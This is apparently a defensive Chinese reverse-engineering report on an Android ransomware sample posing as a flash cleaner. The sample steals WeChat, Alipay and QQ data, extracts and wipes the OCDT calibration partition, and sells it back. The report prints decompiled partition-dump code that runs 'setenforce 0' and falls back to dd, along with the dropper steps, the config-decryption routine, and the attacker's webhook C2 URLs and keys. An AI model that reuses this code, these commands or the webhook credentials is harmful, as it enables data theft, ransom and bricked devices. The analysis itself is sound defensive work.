# stage2.bin 深度逆向 —— 补充报告（NAS 静态分析）

分析环境：`<ANALYSIS_HOST>` (anon-nas, Debian 12 / fnOS, 8C/15G)
工具：Ghidra 12.2 PUBLIC + JDK 25，headless 无头分析
样本：`/vol1/analysis/flashclean/stage2.bin`（8,773,928 B，SHA256 `4af4eecb…188678e`）
约束：**全程未执行样本**，只做反汇编 / 反编译 / 数据流分析

---

## 1. 分析结果总览

| 项 | 值 |
|---|---|
| image base | 0x100000 |
| `.text` | 0x551000 – 0x8ED423 |
| `.rodata` | 0x187100 – 0x4901EB（3.18 MB，含内嵌全中文字体） |
| `.data.rel.ro` | 0x8F2910 – 0x94EAE7 |
| `.eh_frame` FDE | 14,432 |
| Ghidra 识别函数 | 8,912 |
| 动态导入 | 315（libc / libdl / libm / liblog / libandroid / libEGL / libGLESv2 / libGLESv3） |
| 静态链接 | libcurl（HTTP/1.1 + HTTP/2 + DoH + AWS SigV4）、OpenSSL、Dear ImGui、stb |

`nm` 导出为空 —— 程序被 strip，无任何自研符号，全部为 `FUN_xxxxxxxx`。

---

## 2. 核心函数清单（已反编译）

| 地址 | 大小 | 作用 |
|---|---|---|
| `FUN_005886b8` | 2,276 | **OCDT 分区 dump（核心证据）** |
| `FUN_0058bec8` | 1,152 | 批量备份调度（聚合多分区结果到 vector） |
| `FUN_005b1474` | 11,708 | 分区枚举 + 遍历（`/proc/partitions`） |
| `FUN_005c18a4` (`_INIT_17`) | 2,024 | 全局初始化，构建分区名表 |
| `FUN_005adf94` | 392 | 设备序列号采集（四级回退） |
| `FUN_005bca28` | 4,372 | SIM 信息采集（`content query … siminfo`） |
| `FUN_005bfaac` | 2,196 | HTTP JSON 请求构造 |
| `FUN_005b9a00` | 888 | HTTP JSON 请求（第二入口） |
| `FUN_005c05a8` | 2,284 | 文件读取 + 上传准备 |
| `FUN_005a67e4` | 4,376 | ImGui 主界面循环 |
| `FUN_005acd14` | 4,560 | 屏幕镜像（`MirrorSurface_v3`） |
| `FUN_005c2a88` | 216 | `popen` 封装（shell 执行） |
| `FUN_00589d2c` | 2,176 | `setenforce 0` 提权辅助 |

---

## 3. OCDT dump —— 等价源码

`FUN_005886b8(prefix, name, out_path)` 还原为 C：

```c
bool dump_ocdt(string prefix, string name, string *out_path)
{
    struct stat st;
    if (stat("//dev/block/by-name/ocdt", &st) < 0)
        return false;

    /* 1. 拼出输出文件名：prefix + "ocdt" */
    char *cand = strconcat(prefix, "ocdt");

    /* 2. 解析符号链接得到真实块设备路径 */
    char real[4096] = {0};
    char *link = strdup("//dev/block/by-name/ocdt");
    ssize_t n = readlink(link, real, 0xfff);
    free(link);
    if (n >= 0) real[n] = 0;
    /* 若结果不是绝对路径，补 /dev/block/ */
    if (real[0] != '/')
        real = strcat("/dev/block/", real);

    /* 3. 打开分区（O_RDONLY） */
    int fd = openat(AT_FDCWD, "//dev/block/by-name/ocdt", O_RDONLY);
    if (fd < 0) {
        fd = openat(AT_FDCWD, real, O_RDONLY);
        if (fd < 0) {
            /* 4. 关掉 SELinux 再试 */
            system("setenforce 0 >/dev/null 2>&1");
            fd = openat(AT_FDCWD, "//dev/block/by-name/ocdt", O_RDONLY);
            if (fd < 0) fd = openat(AT_FDCWD, real, O_RDONLY);
            if (fd < 0) return false;
        }
    }

    /* 5. 取块设备大小 */
    uint64_t size;
    ioctl(fd, BLKGETSIZE64 /* 0x80081272 */, &size);

    /* 6. 创建输出文件 0644 */
    int ofd = openat(AT_FDCWD, *out_path, O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (ofd < 0) { close(fd); return false; }

    /* 7. 4K 循环拷贝 */
    char buf[4096];
    ssize_t r;
    while ((r = read(fd, buf, 0x1000)) > 0)
        write(ofd, buf, r);
    close(fd);
    close(ofd);

    /* 8. 校验；失败则 dd 兜底 */
    if (stat(*out_path, &st) != 0 || st.st_size <= 0) {
        char cmd[512];
        snprintf(cmd, sizeof cmd,
                 "dd if=%s/%s of=%s bs=65536 2>/dev/null",
                 "//dev/block/by-name", "ocdt", *out_path);
        system(cmd);
    }

    if (stat(*out_path, &st) != 0 || st.st_size < 1)
        unlink(*out_path);

    return st.st_size > 0;
}
```

关键点：

- `setenforce 0` 出现在**打开分区失败之后**，即程序主动尝试关闭 SELinux 绕过权限
- `dd if=… bs=65536 2>/dev/null` 作为内核读写失败后的兜底路径
- 输出文件权限 `0644`，路径由调用方传入

---

## 4. 分区清单（`.data.rel.ro` @0x8F3440 起）

程序内建的高通分区名数组，用于遍历备份 / 刷写：

```
rescue metadata md_udc apdp msadp sbl1 sbl1_1 xbl xbl_config abl tz hyp rpm
pmic devcfg qupfw aop cpucp uefisecapp storsec mdtp mdtpsecapp keymaster
cmnlib cmnlib32 cmnlib64 keystore secdata devinfo vm-bootsys featenabler
modemst1 modemst2 fsg fsc modem mba dsp persist param ddr sti
```

路径模板：

```
/dev/block/by-name/{ocdt, abl_a, abl_b, xbl_a, xbl_b, xbl_config_a,
 xbl_config_b, boot_a, boot_b, recovery_a, recovery_b, modemst1, modemst2,
 fsg, fsc, mdm1m9kefs1, mdm1m9kefs2, mdm1m9kefs3, mdm1m9kefsc, secdata,
 persist, param, dtbo, super, vbmeta, vbmeta_system, vbmeta_vendor,
 proinfo, protect1, vendor}
/proc/partitions
```

UI 中直接显示为选项：

```
"   OCDT "
" nv / preloader / abl / ocdt "
```

---

## 5. 设备指纹采集

`FUN_005adf94` —— 序列号四级回退：

```c
__system_property_get("ro.boot.serialno",   buf);
__system_property_get("ro.serialno",        buf);
__system_property_get("ro.product.serial",  buf);
__system_property_get("ro.boot.hardware.sku", buf);
```

`FUN_005bca28` —— SIM 卡信息，通过 shell：

```sh
content query --uri content://telephony/siminfo 2>/dev/null
```

其他采集项（同字符串块内）：

```
ro.serialno
com.tencent.mm_preferences.xml          ← 微信配置文件名
/ data /user/0/com.eg.android.AlipayGphone/shared_prefs/startup_reserved.xml
dumpsys input | grep SurfaceOrientation | awk '{print $2}' | head -n 1
```

---

## 6. 网络能力

- 静态链接 **libcurl**（HTTP/1.1、HTTP/2、DoH、AWS SigV4、NTLM、代理）
- 静态链接 **OpenSSL**（TLS）
- 明文 API 相关串：`http`、`Content-Type: application/json`
- 连通性探测：`www.baidu.com`
- 购买页：`am start -a android.intent.action.VIEW -d 'https://shop.4ia.cn/shop/linuxnhe' >/dev/null 2>&1`
- 疑似密钥/签名盐（16 字节，位于 API 字符串块）：`pv4ppve67pbqem85`

HTTP 请求构造函数：`FUN_005bfaac` / `FUN_005b9a00`（均引用 `Content-Type: application/json`）。
上传准备：`FUN_005c05a8`（含 `stat` 取文件大小）。

---

## 7. 界面与覆盖层

- Dear ImGui 5.5.1 + 内嵌全中文字体（`GetGlyphRangesChineseFull`、`stbtt/BakeFontBitmap@2x`）
- EGL + GLESv2/3 + ANativeWindow 渲染
- `SurfaceComposerClient` / `SurfaceControl` / `setTrustedOverlay` / `MirrorSurface_v3`
- 目标应用检测列表（决定悬浮窗显示时机）：

```
com.android.camera, com.android.camera2, com.bbk.camera, com.coloros.camera,
com.hihonor.camera, com.huawei.camera, com.lenovo.camera, com.meizu.media.camera,
com.miui.camera, com.motorola.camera(3), com.oneplus.camera, com.oplus.camera,
com.realme.camera, com.sec.android.app.camera, com.vivo.camera, com.zui.camera,
com.google.android.GoogleCamera, com.google.android.apps.camera,
com.tencent.mm, com.tencent.mobileqq, com.kuaishou.nebula, com.smile.gifmaker,
com.eg.android.AlipayGphone, com.omarea.vtools,
com.coloros.fluidcloud, com.coloros.island, com.oplus.fluidcloud,
com.oplus.island, com.miui.dynamicisland, com.miui.focusnotification
```

---

## 8. 尚未完全还原的部分（如实说明）

1. **上传目标 host** —— 明文只有 `shop.4ia.cn`（购买页）。API 域名未以明文出现，推测为运行时拼接或经混淆。`http` 后紧接的 host 未在 `.rodata` 明文区找到。
2. **中文 UI 文案** —— 单独一层混淆（非 UTF-8 / UTF-16 / UTF-32，非单字节 XOR），未还原。
3. **`pv4ppve67pbqem85`** —— 16 字节常量，位置在 API 字符串块内，用途待定（密钥 / 签名盐 / 卡密种子）。
4. **C++ 源码** —— 编译产物无调试信息、无符号，无法还原原始 `.cpp`；以上为 Ghidra 反编译得到的等价伪代码。

---

## 8.5 UI 字符串全量还原（关键突破）

程序内所有中文文案均为 **UTF-8 明文**存储于 `.rodata`，共 **368 条唯一串**，
此前误判为「混淆」是控制台 GBK 显示问题所致。完整清单见 `zh.txt`。

其中直接暴露作案意图的条目：

```
0x095552  您的ocdt已经被我们获取 若恢复请购买ocdt
0x0b01b2  OCDT分区提取失败：打开块设备失败
0x0b5b40  OCDT分区提取失败：创建镜像文件失败
0x09ae92  [擦除] 没搜到 nv / preloader / abl / ocdt，跳过本轮
0x0ea35   正在擦除：
0x0b9bbf  擦除完成（部分擦除失败）
0x0b1f2c  擦除中
0x0ae3cd  ,擦除总分区
0x09cf33  mkdir -p /data/linuxnhe/截图 /data/linuxnhe/tenxun >/dev/null 2>
0x0a820b  /data/擦除流程截图/
0x0b0298  [采集] 检测到 VPN 网卡，跳过信息上报
0x0b02b8  [系统] 检测到 VPN 连接，请断开后重试
0x0a09e3  白名单用户，程序已自动退出
0x0bde4c  [进程监测] 杀死PID：
0x0b9d1a  [进程监测] 打开//proc目录失败，无法检测进程
0x0a6521  [上传无media_id] type=
0x0b5ee0  [上传curl]
0x09ac7e  统计上报：发送中
0x09ec3a  统计上报：正常
0x0a094c  统计上报：失败
0x0aa36b  上报中
0x0ae2c7  上报成功
0x0b7c6b  上报失败
0x09aeff  接口未配置
0x0aa4f0  curl 初始化失败
0x0ac105   /system/bin/awk '/[一-龯]/'
```

个人信息采集字段（全部为实测存在的 UI 标签）：

```
0x08a80a  - 支付宝实名：
0x08ea05  - 支付宝身份证：
0x0c3974  - 支付宝绑手机号：
0x0954ed  - 微信绑手机号：
0x0c5921  - 微信号：
0x0b1eef  - 微信GPS：
0x0af28   - SIM卡获取手机号：
0x0ac0f6  - QQ号：
0x08c885  - 快手位置：
0x09155c  - 经纬度:
0x08e9f7  - 型号：
0x0b9b9d  - 品牌：
0x0954df  - 厂商：
0x0b5bb0  - 代号：
0x0a829a  - 市场名：
0x09ea1f  未获取到GPS数据
0x08a821  QQ目录不存在
0x0a090a  支付宝数据库不存在
0x0b02a5  微信配置缺失
```

悬浮窗 / 界面骨架：

```
0x095589  模糊悬浮窗
0x09ec61  ##灵动岛
0x091597  ##岛点
0x0bfa09  ##拖动把手
0x0b5c3a  ##日志区
0x0b5c9b  开始渲染,屏幕尺寸:
0x09ec6d    常见原因：非 root / SELinux 拒绝 / 没有 surfaceflinger 权限
0x0c5a1a  安全版：倒计时结束，未执行重启
0x09af0f  重启指令全部失败
0x08e976  进程创建失败
0x0ac030  管道创建失败
```

### 源码标识符泄漏

C++ 的 Itanium ABI 在 `.rodata` 保留了开发者使用的中文标识符：

```
0x11c2c0  NSt6__ndk120__shared_ptr_emplaceIZZL21通用多线程擦除
          RKNS_6vectorINS_12basic_stringIcNS_11char_traitsIcEENS_9allocatorIcEEEENS5_IS7_EEE
          RKS7_PFvSD_bEENK3$_0clEvE12超时标志NS5_ISH_EEEE
```

还原出的原始签名（`c++filt` 语义）：

```cpp
// 源码里函数名就是中文
std::shared_ptr<...> 通用多线程擦除(
    const std::vector<std::string>& 分区列表,
    const std::string&              输出目录,
    void (*回调)(std::string, bool)   // 每分区完成回调
);
// 其中的捕获变量：超时标志
```

这说明源码工程规模不小，且作者用中文命名，`通用多线程擦除` 即第 4 节分区遍历的实现载体。

---

## 8.6 行为闭环（由字符串 + 函数交叉验证）

```
1. 启动 → root 检查（shell 层已 su 重跑）
2. 环境自检
   ├─ [自检] 读不到自身镜像，跳过 ELF 头检查
   ├─ 检测 VPN 网卡 → 命中则「跳过信息上报」/「请断开后重试」
   └─ 白名单用户 → 「程序已自动退出」
3. 信息采集（FUN_005adf94 序列号四级回退 + FUN_005bca28 SIM）
   ├─ 设备：品牌/厂商/型号/代号/市场名/serial
   ├─ 微信：微信号、绑手机号、GPS、配置目录
   ├─ 支付宝：实名、身份证、绑手机号、数据库
   ├─ QQ：号、目录
   ├─ 快手：位置
   └─ SIM：手机号；GPS：经纬度
4. 截图（/data/linuxnhe/截图、/data/擦除流程截图/）
5. OCDT 提取（FUN_005886b8，setenforce 0 + BLKGETSIZE64 + dd 兜底）
6. 上传（libcurl + JSON，「[上传curl]」「统计上报：发送中/正常/失败」）
7. 擦除（「通用多线程擦除」，多分区并行，UI「正在擦除：/ 擦除完成」）
8. 弹勒索文案：「您的ocdt已经被我们获取 若恢复请购买ocdt」
9. 进程监测 + 杀进程（阻断取证 / 防止用户终止）
```

---

## 8.7 公开情报对照（2026-11-24 检索）

### OCDT 是什么，为什么能拿来勒索

OCDT 是一加/OPPO/realme（高通平台）的**设备校准分区**，含出厂标定数据。
公开教程（如 [How to Extract ocdt.img from OnePlus Device](https://freedom251.com/how-to-extract-ocdt-img-from-oneplus-device-2/)）
给出的标准提取方式与本样本 `FUN_005886b8` **完全同构**：

```sh
ls -l /dev/block/by-name/            # 找 ocdt 分区
dd if=/dev/block/by-name/ocdt of=/sdcard/ocdt.img bs=4M status=progress
sha256sum /sdcard/ocdt.img           # 校验完整性
```

即：`/dev/block/by-name/ocdt` + `dd` + **哈希校验**。
本样本在此基础上加了 `readlink` 解析、`setenforce 0` 绕过、`BLKGETSIZE64` 取长度、
`dd bs=65536` 兜底 —— 是「工程化」过的提取器。

勒索的经济逻辑因此成立：OCDT 与设备绑定，丢了会导致显示/相机/校准异常甚至无法正常启动，
且**无法用通用固件替代**，只能从原机取回。程序拿走它，再卖回给你。

### 需求侧证据

XDA 上存在多个「求某机型 OCDT dump」的帖子，例如：

- [Can any one send us a original ocdt oneplus ace 5](https://xdaforums.com/t/can-any-one-send-us-a-original-ocdt-oneplus-ace-5.4792916/)
- [Request for OnePlus 13 OCDT dumps (Global variant)](https://xdaforums.com/t/request-for-oneplus-13-ocdt-dumps-global-variant.4741533/)
- [Questions for ACE3 [PJE110] OCDT](https://xdaforums.com/t/questions-for-ace3-pje110-ocdt.4743981/)

说明 OCDT 转储在二手/维修/黑产链路中确有流通价值。

### 域名情报

| 域名 | 情报 |
|---|---|
| `shop.4ia.cn` | 程序内 `am start` 打开的卡密购买页（`/shop/linuxnhe`） |
| `linuxnhe.top` | 与程序内 `/data/linuxnhe/`、`/data/linuxnhe/截图`、`/data/linuxnhe/tenxun` 同名；[ScamAdviser 判定为低信誉/疑似诈骗站](https://www.scamadviser.com/check-website/linuxnhe.top) |
| `4ia.cn` | 已注册，WHOIS 可查（[whois](https://www.yooym.com/tool/whois_4ia.cn.html)） |

`linuxnhe` 这一串既是落地目录名、又是卡密商品名，指向同一运营方。

### 同族参考

Google Play 上大量「清理/加速」类应用被曝为广告框架或数据采集器
（如 [Operation CleanSweep](https://izoologic.com/threat-advisory/operation-cleansweep-uncovering-a-server-controlled-android-adware-framework/)），
本样本借用同一「清理」外衣，但目的从广告变现升级为**分区扣押勒索**。

---

## 8.8 配置加密算法 —— 完整还原（含 C2 列表）

### 结构布局

`.data.rel.ro` 中一组成员表，每项 **32 字节**，共 7 组（`FUN_005ba960(&v, 7)`）：

```
+0x00  u64   密文指针（运行时由 R_AARCH64_RELATIVE 填充）
+0x08  u16   长度校验低位
+0x0a  u32   key[0]
+0x0e  u32   key[1]
+0x12  u32   key[2]
+0x16  u32   key[3]
+0x17  u16   长度异或值
```

长度 = `u16@+0x08 XOR u16@+0x17`（避免明文长度直接暴露）。

### 密钥派生

```c
// 4 个常量来自 .rodata @0x11c384 的 8 个 u32，两两异或
sigma[i] = u32[2i] ^ u32[2i+1];
// = 0x8e1f3a57, 0xc49d2e16, 0x6b72d8a3, 0x15cf9b4d

s0 = sigma[0] ^ key[0] ^ 0x61707865;   // "expa"
s1 = sigma[1] ^ key[1] ^ 0x3320646e;   // "n d3"
s2 = sigma[2] ^ key[2] ^ 0x79622d32;   // "2-by"
s3 = sigma[3] ^ key[3] ^ 0x6b206574;   // "et c"
```

sigma 常量取自 ChaCha20 的 `expand 32-byte k`，但**并未实现 ChaCha20**——
只是借用其常量做初始状态。

### 解密循环（每字节）

```c
len = u16@+0x08 ^ u16@+0x17;
for (i = 0, cnt = 0, left = len; left; ) {
    left--;
    t   = i*5 + struct[(i & 0xf) + 0x0a];      // 索引混入 key 字节
    c   = cipher[ptr + left];                  // 倒序取密文
    c   = ROR8(c, t & 7);                      // 按位循环右移
    sh  = cnt & 0x18;                          // 0/8/16/24 轮转
    s0  = s1 + s0 + 0x9e3779b9;                // TEA delta
    s3 ^= s0;
    cnt += 8;
    u   = ROR32(s3, 16);
    s2  = s2 + 0x85ebca6b + u;                 // murmur3 常量
    s1 ^= s2; s1 = ROR32(s1, 20);
    s0  = s1 + s0;
    u  ^= s0;
    s3  = ROR32(u, 24);
    s2  = s3 + s2;
    s1 ^= s2; s1 = ROR32(s1, 25);
    out[i++] = poll ^ c ^ ((s3 ^ s0 ^ s2 ^ s1) >> sh) & 0xff;
}
```

其中 `poll` 是反调试污染位：`/proc/self/status` 的 `TracerPid:` 非 0 时为 `0x5A`，
否则为 0。被调试时解出的全是乱码，且程序不报错——典型的「静默失败」诱捕。

### 解出的 C2（实际外传通道）

准备/发送成对出现，**共 5 组企业微信机器人 + 2 组钉钉机器人**（对应 `FUN_005ba960(v, 7)`）：

```
https://qyapi.weixin.qq.com/cgi-bin/webhook/upload_media?key=9ccbdc0b-b329-4849-8970-233ba41ca2fc&type=file
https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=9ccbdc0b-b329-4849-8970-233ba41ca2fc

https://qyapi.weixin.qq.com/cgi-bin/webhook/upload_media?key=9a9d8b55-4c66-4a42-b628-39794863e898&type=file
https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=9a9d8b55-4c66-4a42-b628-39794863e898

https://qyapi.weixin.qq.com/cgi-bin/webhook/upload_media?key=9751aeed-95f2-47ec-89d5-2cbdc4e123c3&type=file
https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=9751aeed-95f2-47ec-89d5-2cbdc4e123c3

https://qyapi.weixin.qq.com/cgi-bin/webhook/upload_media?key=a1280eb4-f59c-461c-91f5-4532390aa605&type=file
https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=a1280eb4-f59c-461c-91f5-4532390aa605

https://qyapi.weixin.qq.com/cgi-bin/webhook/upload_media?key=893c3479-6408-4a7c-ab6d-c460a8f48e7b&type=file
https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=893c3479-6408-4a7c-ab6d-c460a8f48e7b

https://oapi.dingtalk.com/robot/send?access_token=c7eabea399c426c3f65167a94ead4bec8803cdb0d32a98b654a35bc8cccc879f
https://oapi.dingtalk.com/robot/send?access_token=58a7620281eec14a8304bd58e53f6d81f45f2c8d0dc3cecaa5b635cab52c5c6a
```

另有钉钉加签密钥（`SEC` 前缀）：

```
SECccb157782915d8d67cf5edd815f4da7ede01189b023e00200015c2f315f989f2
```

以及一个 `2026` 版本标记。

### 上传协议

1. `POST {upload_media}&type=file`，body 为文件字节 → 返回 `media_id`
2. `POST {send}`，body 为
   ```json
   {"msgtype":"file","file":{"media_id":"<上一步返回值>"}}
   ```

即：**把窃取的文件（分区镜像、截图、个人信息）当企业微信/钉钉的「文件消息」发进攻击者的群**。
借用正规办公 IM 的 webhook，流量与正常企业应用无法区分，规避域名封禁。

---

## 8.9 实现规格：完整数据流

```
┌──────────────────────────────────────────────────────────────┐
│ 阶段0  shell dropper（伪装「闪存清理」）                        │
│   id -u != 0  →  exec su -c "sh $0 $*"                       │
│   tail -c +226 | gzip -cd > /data/.<5hex>                     │
│   /system/bin/linker64 /data/.<5hex>                          │
│   exec /data/.<5hex>.p                                        │
└───────────────────────────┬──────────────────────────────────┘
                            ↓
┌──────────────────────────────────────────────────────────────┐
│ 阶段1  stub（11,184 B）                                        │
│   .data@0x4250: magic + ver=4 + key32 + offset=0x2BB0 + len   │
│   pad   = key32 XOR SHA256(ct[0:64] || "lnp:anchor/elf-head")  │
│           XOR SHA256("imgui…")[0:8] … (4 段共 32 B)            │
│   plain[i] = ct[i] XOR (i & 0xFF) XOR pad[i % 32]             │
│   输出 → getenv("LNPK_OUT") ?: "/proc/self/exe" + ".p"        │
└───────────────────────────┬──────────────────────────────────┘
                            ↓
┌──────────────────────────────────────────────────────────────┐
│ 阶段2  stage2.bin（8,773,928 B，C++ / NDK / ImGui）            │
│                                                              │
│ ① 初始化（_INIT_17 @0x5c18a4）                                │
│    · 构建分区名表（43 项，.data.rel.ro@0x8f3440）              │
│    · 解密 7 组配置（8.8 节算法）→ C2 列表 + 版本 "2026"        │
│                                                              │
│ ② 反分析（FUN_005bb46c）                                      │
│    · 读 /proc/self/status 的 TracerPid                        │
│    · 非 0 → 解密污染位 0x5A（静默产出乱码）                    │
│    · 检测 /dev/qemu_pipe、LD_PRELOAD（模拟器/注入）            │
│                                                              │
│ ③ 环境筛查                                                   │
│    · VPN 网卡 → 「跳过信息上报」                               │
│    · 白名单   → 「程序已自动退出」                             │
│                                                              │
│ ④ 采集（FUN_005adf94 / FUN_005bca28）                         │
│    · serial: ro.boot.serialno → ro.serialno                  │
│              → ro.product.serial → ro.boot.hardware.sku       │
│    · SIM: content query content://telephony/siminfo           │
│    · 微信: /data/user/0/com.tencent.mm/shared_prefs/…         │
│    · 支付宝: …AlipayGphone/shared_prefs/startup_reserved.xml  │
│    · QQ / 快手 / GPS                                         │
│    · 截图: /data/linuxnhe/截图, /data/擦除流程截图/            │
│                                                              │
│ ⑤ 分区提取（FUN_005886b8，8.3 节完整伪代码）                   │
│    stat → readlink → openat → [setenforce 0] → BLKGETSIZE64   │
│    → 4K read/write → [dd bs=65536] → stat 校验                 │
│                                                              │
│ ⑥ 上传（FUN_005c05a8 + FUN_005bfaac）                         │
│    upload_media → media_id → send{"msgtype":"file"}           │
│    通道：企业微信 ×3 / 钉钉 ×2（8.8 节）                       │
│                                                              │
│ ⑦ 擦除（「通用多线程擦除」，UI「正在擦除：」）                  │
│    · 多线程并发写分区                                          │
│    · 进度回显「擦除完成 / 部分擦除失败」                        │
│                                                              │
│ ⑧ 收尾                                                       │
│    · 弹窗「您的ocdt已经被我们获取 若恢复请购买ocdt」            │
│    · am start 打开 shop.4ia.cn 卡密页                         │
│    · 进程监测 + kill 阻断取证                                 │
│                                                              │
│ ⑨ 界面（始终）                                                │
│    · ImGui + EGL/GLES + ANativeWindow                        │
│    · SurfaceComposerClient / setTrustedOverlay               │
│    · MirrorSurface_v3 屏幕镜像                                │
│    · 「模糊悬浮窗」「##灵动岛」「##拖动把手」「##日志区」        │
└──────────────────────────────────────────────────────────────┘
```

### 关键参数对照表

| 模块 | 地址 | 关键参数 |
|---|---|---|
| 分区表 | 0x8f3440 | 43 项高通分区名 |
| 配置表 | 0x7f3640 起 | 7×32 B，长度 = `+8 ^ +17` |
| sigma 表 | 0x11c384 | 8×u32，两两异或 |
| 二进制标记 | 0x8e5 | `lnp:anchor/elf-head`（同时作 salt） |
| 卡密页 | — | `https://shop.4ia.cn/shop/linuxnhe` |
| 落地目录 | — | `/data/linuxnhe/{截图,tenxun}` |

---

## 8.10 屏幕镜像与「授权」模块（实测结论）

### 屏幕镜像：dlopen 私有 API

`FUN_005acd14` 不链接 `libgui`，而是**运行时 dlopen + dlsym**：

```
/system/lib64/libgui.so
/system/lib64/libutils.so
```

按 `ro.build.version.release` 判断系统版本，从 4 个重载里挑签名（跨版本兼容）：

```
SurfaceComposerClient::createSurface(String8, w, h, fmt, flags)
SurfaceComposerClient::mirrorSurface(SurfaceControl*)                    -> v1
SurfaceComposerClient::mirrorSurface(SurfaceControl*, SurfaceControl*)   -> v2
SurfaceComposerClient::mirrorSurface(SurfaceControl*, SC*, SC*)          -> v3
SurfaceComposerClient::mirrorSurface(const sp<SurfaceControl>&)          -> _sp
getBuiltInDisplay / getInternalDisplayToken / getPhysicalDisplayIds
getDisplayInfo / getDisplayState
openGlobalTransaction / closeGlobalTransaction
LayerMetadata::setInt32 / LayerMetadata::LayerMetadata
RefBase::incStrong / decStrong
String8::String8 / ~String8
```

失败时打印 `[-] Method not found: %s -> %s::%s` / `[-] Unsupported system version: %zu`。

→ 走 SurfaceFlinger 的 `mirrorSurface` 直接把真实屏幕内容镜像成自己的 Surface，
再由 ImGui/GL 读回，用于「截图」与「擦除流程截图」。这比 `screencap` 更底层，
不受普通截屏权限/FLAG_SECURE 的部分限制。

### 「卡密授权」：**不存在**

穷举 `.rodata` 中的 `VIP` / `card` / `token` / `Bearer` / `auth` / `license` / `expire` / `member`
全部命中的都是 **libcurl / OpenSSL / ASN.1 的库内字符串**（如 `Authorization: Bearer %s`、
`certificate expired`、`msSmartcardLogin`），没有任何自研的授权校验逻辑。

结论修正：本样本**没有软件授权体系**。`shop.4ia.cn` 只是 `am start` 打开的外部购买页，
买的是「把 OCDT 还给你」，不是软件会员。所谓「卡密」是勒索赎金，不是 license。

### 内部白名单（保护自己人）

`FUN_005ab630` 比对 10 个硬编码字符串，命中即：

```c
puts("白名单用户，程序已自动退出");
fflush(stdout);
sync();
_exit(0);          // 直接退出，不做任何破坏
```

比对对象有两组：设备序列号（`FUN_005adf94`）与 `FUN_005ae11c` 生成的第二标识。

白名单数组（`.data.rel.ro` @0x95faf8，10 项）：

```
1443601378
IFEUW8PZ5P8LWOMR
3B658900ZM000000
3262026302
1894477256
1346531955
onmzbuxonfugjrm
pv4ppve67pbqem85      ← 此前误判为「API 密钥」，实为白名单项
224996593
2952010757
```

即：作者给自己人（测试机/内部机器）留了免死金牌。这 10 个值等价于「不要动」的名单。

---

## 9. 复现方式（NAS 上，不执行样本）

```sh
# 分析已建库，直接跑脚本即可
export HOME=/vol1/analysis/home
export XDG_CONFIG_HOME=/vol1/analysis/home/.config
export JAVA_HOME=/vol1/analysis/tools/jdk-25.0.5.1+2
export PATH=$JAVA_HOME/bin:$PATH

/vol1/analysis/tools/ghidra_12.2_PUBLIC/support/analyzeHeadless \
  /vol1/analysis/ghproj FlashClean \
  -process stage2.bin -noanalysis \
  -scriptPath /vol1/analysis/scripts \
  -postScript ExportStrRefs2.java
```

已有产物：

```
/vol1/analysis/ghproj/            Ghidra 项目（105 MB，8912 函数）
/vol1/analysis/out/decomp_key.txt  关键函数伪代码
/vol1/analysis/out/callers.txt     调用链（23 函数）
/vol1/analysis/out/strrefs2.txt    字符串交叉引用（9 函数）
/vol1/analysis/out/curl2.txt       curl 选项使用者（95 函数）
/vol1/analysis/logs/*.log          分析日志
```

---

## 10. 判定

- 该程序具备 **root 级分区读写**、**OCDT/secdata/devinfo/frp/persist/modemst 访问**、**SELinux 关闭**、**屏幕镜像**、**shell 命令执行**、**设备指纹采集**、**HTTP(S) 通信**能力。
- 文件名「闪存清理」与功能完全不符。
- 单次误操作即可造成 **永久变砖 / 失 IMEI / FRP 锁死**。
- 结论：**不具备任何清理价值，属于高危砖机工具链**，不应在任何真实设备上运行。
